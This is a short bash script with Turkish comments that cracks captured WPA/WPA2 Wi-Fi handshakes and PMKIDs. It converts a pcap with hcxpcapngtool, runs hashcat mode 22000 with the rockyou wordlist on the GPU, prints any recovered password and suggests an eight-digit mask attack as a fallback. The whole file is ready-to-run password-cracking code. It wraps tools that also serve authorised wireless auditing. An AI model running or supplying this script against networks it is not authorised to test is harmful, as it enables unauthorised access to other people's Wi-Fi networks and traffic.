#!/bin/bash
# hccrack — hashcat ile HIZLI kir (GPU/Metal) + PMKID destegi.
# pcap -> hcxpcapngtool (22000: EAPOL + PMKID) -> hashcat -m 22000.
# Kullanim: hccrack.sh [pcap] [wordlist]   (vars: /tmp/hs_last.pcap, ~/rockyou.txt)
PCAP="${1:-/tmp/hs_last.pcap}"; WL="${2:-$HOME/rockyou.txt}"
command -v hashcat >/dev/null || { echo "hashcat yok -> brew install hashcat"; exit 1; }
command -v hcxpcapngtool >/dev/null || { echo "hcxpcapngtool yok -> brew install hcxtools"; exit 1; }
[ -s "$PCAP" ] || { echo "pcap yok: $PCAP"; exit 1; }
[ -s "$WL" ] || { echo "wordlist yok: $WL"; exit 1; }
H=/tmp/hc.22000; rm -f "$H" /tmp/hc.cracked
hcxpcapngtool -o "$H" "$PCAP" >/tmp/hc.conv 2>&1
[ -s "$H" ] || { echo ">> Handshake/PMKID cikarilamadi (gecerli EAPOL/PMKID yok)."; exit 2; }
echo ">> hashcat -m 22000 ($(grep -c . "$H") hash) — GPU/Metal, wordlist: $(basename "$WL")"
hashcat -m 22000 "$H" "$WL" --quiet -o /tmp/hc.cracked >/dev/null 2>&1
PW=$(hashcat -m 22000 "$H" --show 2>/dev/null | head -1 | cut -d: -f2-)
if [ -n "$PW" ]; then
  echo "*** SIFRE BULUNDU: '$PW' ***"
else
  echo ">> Bu wordlist'te bulunamadi. mask dene: hashcat -m 22000 $H -a 3 '?d?d?d?d?d?d?d?d'"
fi
